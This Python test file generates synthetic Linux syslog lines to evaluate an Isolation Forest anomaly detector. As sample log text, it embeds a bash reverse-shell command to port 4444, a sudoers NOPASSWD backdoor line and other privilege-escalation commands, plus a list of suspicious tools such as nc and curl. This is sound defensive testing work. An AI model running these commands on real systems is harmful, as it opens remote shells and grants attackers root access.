#!/usr/bin/env python3
"""
Linux Anomalous Log Generator
Generates system logs with various anomalous behaviors for testing
Isolation Forest anomaly detection models.

The generator creates normal logs, failed auth logs, privilege escalation logs,
reverse shell logs, resource exhaustion logs, suspicious network logs, file tampering logs,
port scan logs, 
"""

import random
from datetime import datetime, timedelta
import socket
from typing import IO
from Log_Collection_Module.RawLog import RawLog
from Log_Parsing_Module.ParsedLog import ParsedLog
from Storage_Module.DatabaseManager import DatabaseManager
from Log_Collection_Module.LogManager import LogManager
from Log_Parsing_Module.LogParserManager import LogParserManager
from ML_Analysis.MLAnalysisManager import MLAnalysisManager
from pathlib import Path

class LinuxLogGenerator:
    def __init__(self, hostname=None):
        self.hostname = hostname or socket.gethostname()
        self.normal_processes = [
            "systemd", "NetworkManager", "pulseaudio", "gnome-shell",
            "firefox.desktop", "chrome.desktop", "discord.desktop",
            "code.desktop", "dbus-daemon", "snapd"
        ]
        self.suspicious_processes = [
            "nc", "ncat", "bash", "sh", "python3", "perl", "wget", "curl"
        ]
        
    def _format_timestamp(self, dt):
        """Format timestamp in syslog format"""
        tz_offset = "-04:00"  # Adjust as needed
        return dt.strftime(f"%Y-%m-%dT%H:%M:%S.%f")[:-3] + tz_offset
    
    def _generate_normal_log(self, timestamp):
        """Generate a normal-looking log entry"""
        process = random.choice(self.normal_processes)
        pid = random.randint(1000, 30000)
        
        normal_messages = [
            f"Application started successfully",
            f"Connection established to service",
            f"Heartbeat ACK received",
            f"Cache updated",
            f"Configuration loaded",
            f"Service running normally",
            f"Request processed successfully",
            f"Update check completed",
            f"Session initialized",
            f"Data synchronized"
        ]
        
        message = random.choice(normal_messages)
        time_str = timestamp.strftime("%H:%M:%S.%f")[:-3]
        
        return f"{self._format_timestamp(timestamp)} {self.hostname} {process}[{pid}]: {time_str} › {message}"
    
    def generate_failed_auth_logs(self, start_time, count=50):
        """Anomaly: Brute force authentication attempts"""
        logs = []
        current_time = start_time
        
        for i in range(count):
            pid = random.randint(5000, 6000)
            username = random.choice(["admin", "root", "user", "test", "administrator"])
            time_str = current_time.strftime("%H:%M:%S.%f")[:-3]
            
            log = f"{self._format_timestamp(current_time)} {self.hostname} sshd[{pid}]: {time_str} › Failed password for {username} from 192.168.1.{random.randint(100, 250)} port {random.randint(40000, 60000)}"
            logs.append(log)
            current_time += timedelta(seconds=random.uniform(0.5, 2))
        
        return logs
    
    def generate_privilege_escalation_logs(self, start_time, count=10):
        """Anomaly: Privilege escalation attempts"""
        logs = []
        current_time = start_time
        
        suspicious_commands = [
            "find / -perm -4000",
            "sudo su -",
            "chmod +s /bin/bash",
            "useradd -m -s /bin/bash hacker",
            "echo 'hacker ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers",
            "cat /etc/shadow",
            "chmod 777 /etc/passwd"
        ]
        
        for i in range(count):
            pid = random.randint(7000, 8000)
            cmd = random.choice(suspicious_commands)
            time_str = current_time.strftime("%H:%M:%S.%f")[:-3]
            
            log = f"{self._format_timestamp(current_time)} {self.hostname} sudo[{pid}]: {time_str} › user : command not allowed ; USER={random.choice(['nobody', 'www-data', 'guest'])} ; COMMAND={cmd}"
            logs.append(log)
            current_time += timedelta(seconds=random.uniform(5, 15))
        
        return logs
    
    def generate_reverse_shell_logs(self, start_time, count=5):
        """Anomaly: Reverse shell connection attempts"""
        logs = []
        current_time = start_time
        
        for i in range(count):
            pid = random.randint(8000, 9000)
            time_str = current_time.strftime("%H:%M:%S.%f")[:-3]
            port = random.randint(4444, 4450)
            
            log = f"{self._format_timestamp(current_time)} {self.hostname} bash[{pid}]: {time_str} › Executing: /bin/bash -i >& /dev/tcp/10.0.0.{random.randint(1, 255)}/{port} 0>&1"
            logs.append(log)
            current_time += timedelta(seconds=random.uniform(10, 30))
        
        return logs
    
    def generate_resource_exhaustion_logs(self, start_time, count=100):
        """Anomaly: CPU/Memory exhaustion"""
        logs = []
        current_time = start_time
        
        processes = ["stress-ng", "cryptominer", "fork-bomb"]
        
        for i in range(count):
            pid = random.randint(20000, 25000)
            process = random.choice(processes)
            time_str = current_time.strftime("%H:%M:%S.%f")[:-3]
            cpu_percent = random.randint(95, 100)
            
            log = f"{self._format_timestamp(current_time)} {self.hostname} {process}[{pid}]: {time_str} › CPU usage: {cpu_percent}% | Memory: {random.randint(85, 99)}%"
            logs.append(log)
            current_time += timedelta(milliseconds=random.uniform(100, 500))
        
        return logs
    
    def generate_suspicious_network_logs(self, start_time, count=20):
        """Anomaly: Suspicious network activity"""
        logs = []
        current_time = start_time
        
        suspicious_ips = [
            "185.220.101.1", "192.42.116.41", "103.253.145.23",
            "45.142.215.96", "194.147.140.123"
        ]
        
        for i in range(count):
            pid = random.randint(9000, 10000)
            tool = random.choice(["wget", "curl", "nc"])
            ip = random.choice(suspicious_ips)
            time_str = current_time.strftime("%H:%M:%S.%f")[:-3]
            
            log = f"{self._format_timestamp(current_time)} {self.hostname} {tool}[{pid}]: {time_str} › Connecting to {ip}:{random.randint(8000, 9000)} - suspicious domain detected"
            logs.append(log)
            current_time += timedelta(seconds=random.uniform(2, 8))
        
        return logs
    
    def generate_file_tampering_logs(self, start_time, count=15):
        """Anomaly: System file modifications"""
        logs = []
        current_time = start_time
        
        critical_files = [
            "/etc/passwd", "/etc/shadow", "/etc/sudoers",
            "/etc/ssh/sshd_config", "/etc/crontab", "/root/.ssh/authorized_keys"
        ]
        
        for i in range(count):
            pid = random.randint(10000, 11000)
            file = random.choice(critical_files)
            time_str = current_time.strftime("%H:%M:%S.%f")[:-3]
            
            log = f"{self._format_timestamp(current_time)} {self.hostname} audit[{pid}]: {time_str} › FILE_MODIFY: file={file} user=unknown result=success"
            logs.append(log)
            current_time += timedelta(seconds=random.uniform(3, 10))
        
        return logs
    
    def generate_port_scan_logs(self, start_time, count=30):
        """Anomaly: Port scanning activity"""
        logs = []
        current_time = start_time
        
        for i in range(count):
            pid = random.randint(11000, 12000)
            port = random.randint(1, 65535)
            time_str = current_time.strftime("%H:%M:%S.%f")[:-3]
            
            log = f"{self._format_timestamp(current_time)} {self.hostname} kernel[{pid}]: {time_str} › Connection attempt on port {port} from 172.16.0.{random.randint(1, 255)}"
            logs.append(log)
            current_time += timedelta(milliseconds=random.uniform(50, 200))
        
        return logs

    def generate_normal_logs(self,  start_time : datetime, num_normal : int) -> list[tuple]:
        normal_logs = []
        current_time = start_time
        for _ in range(num_normal):
            normal_logs.append((current_time, self._generate_normal_log(current_time)))
            current_time += timedelta(seconds=random.uniform(1, 10))
        return normal_logs

    def generate_anomalous_logs(self, start_time : datetime, num_anomalies : int) -> list[tuple]:
        num_anomalies = num_anomalies
        anomaly_start = start_time + timedelta(minutes=random.randint(10, 60))
        
        anomaly_generators = [
            (self.generate_failed_auth_logs, 50, "Failed Authentication"),
            (self.generate_privilege_escalation_logs, 10, "Privilege Escalation"),
            (self.generate_reverse_shell_logs, 5, "Reverse Shell"),
            (self.generate_resource_exhaustion_logs, 30, "Resource Exhaustion"),
            (self.generate_suspicious_network_logs, 20, "Suspicious Network"),
            (self.generate_file_tampering_logs, 15, "File Tampering"),
            (self.generate_port_scan_logs, 30, "Port Scanning")
        ]
        
        # Select 2, 3, or 4 random anomaly types
        selected_anomalies = random.sample(anomaly_generators, k=random.randint(2, 4))

        anomalous_logs = []
        anomaly_counts = {}
        
        total_anomalies = 0
        for generator, count, name in selected_anomalies:
            count = int(num_anomalies / len(selected_anomalies))
            anomaly_logs = generator(anomaly_start, count)
            anomaly_counts[name] = len(anomaly_logs)
            total_anomalies += len(anomaly_logs)
            
            for log in anomaly_logs:
                anomalous_logs.append((anomaly_start, log))
            anomaly_start += timedelta(minutes=random.randint(5, 15))

        return anomalous_logs
    
    def generate_mixed_logs(self, num_normal=1000, num_anomalies=20, logFileToWriteTo : IO[str] = None):
        """Generate a mix of normal and anomalous logs"""
        start_time = datetime.now() - timedelta(hours=2)
        all_logs = []
        
        # Generate normal logs
        normal_logs = self.generate_normal_logs(start_time=start_time, num_normal=num_normal)

        # Generate anomalous logs (distributed throughout)
        anomalous_logs = self.generate_anomalous_logs(start_time=start_time, num_anomalies=num_anomalies)

        all_logs = normal_logs + anomalous_logs
        
        # Sort by timestamp
        all_logs.sort(key=lambda x: x[0])

        # Write all generated logs to file
        with open(logFileToWriteTo, 'w') as f:
            for log in all_logs:
                f.write(log[1] + '\n')
                print(log)
        f.close()

        return
        # return [log[1] for log in all_logs], total_anomalies, anomaly_counts


def test_MLAnalyisManager():
    # Setup necessary subsystems
    aDatabaseManager : DatabaseManager = DatabaseManager(":memory:") # Temp database for testing, automatically deleted after Pytest
    aLogManager : LogManager = LogManager(aDatabaseManager=aDatabaseManager)
    aLogParserManager : LogParserManager = LogParserManager()

    # Create test file
    output_file = Path("./syslog")
    offset_file = Path("./syslog.offset") # pygtail stuff

    # Add new log file to the list of logs to watch
    aDatabaseManager.addLogPathsToWatch(newLogPath=output_file)

    # Set intended contamination
    aDatabaseManager.configSet(key="anomalyThreshold", value=0.02)

    # Generate and save anomalous logs
    generator = LinuxLogGenerator()

    print("Generating mixed normal and anomalous logs...")
    generator.generate_mixed_logs(num_normal=1000, num_anomalies=20, logFileToWriteTo=output_file)

    # Now perform fetch-parse-analyze cycle
    newRawLogs : list[RawLog] = aLogManager.fetchLogs()
    newParsedLogs : list[ParsedLog] = aLogParserManager.parseRawLogs(rawLogs=newRawLogs)

    # Store ParsedLogs in temp db
    for curParsedLog in newParsedLogs:
        aDatabaseManager.storeParsedLog(newParsedLog=curParsedLog)


    # Now train, does so automatically upon instantiation
    anMLAnalysisManager : MLAnalysisManager = MLAnalysisManager(aDatabaseManager=aDatabaseManager)

    # TEST 1, test for false-positives
    generator.generate_mixed_logs(num_normal=100, num_anomalies=0, logFileToWriteTo=output_file)
    newRawLogs : list[RawLog] = aLogManager.fetchLogs()
    newParsedLogs : list[ParsedLog] = aLogParserManager.parseRawLogs(rawLogs=newRawLogs)
    anMLAnalysisManager.analyzeParsedLogList(newParsedLogs)

    numFalsePositives = 0
    for curParsedLog in newParsedLogs:
        if(curParsedLog.isAnomalous):
            numFalsePositives += 1

    print(f"False positive rate was {numFalsePositives}%")

    # TEST 2, test for missed anomalies
    generator.generate_mixed_logs(num_normal=0, num_anomalies=100, logFileToWriteTo=output_file)
    newRawLogs : list[RawLog] = aLogManager.fetchLogs()
    newParsedLogs : list[ParsedLog] = aLogParserManager.parseRawLogs(rawLogs=newRawLogs)
    anMLAnalysisManager.analyzeParsedLogList(newParsedLogs)

    numMissedAnomalies = 0
    for curParsedLog in newParsedLogs:
        if(not curParsedLog.isAnomalous):
            numMissedAnomalies += 1

    print(f"Anomaly miss rate was {numMissedAnomalies}%")

    # cleanup files after testing
    output_file.unlink(missing_ok=True)
    offset_file.unlink(missing_ok=True)




   
    


if __name__ == "__main__":
    main()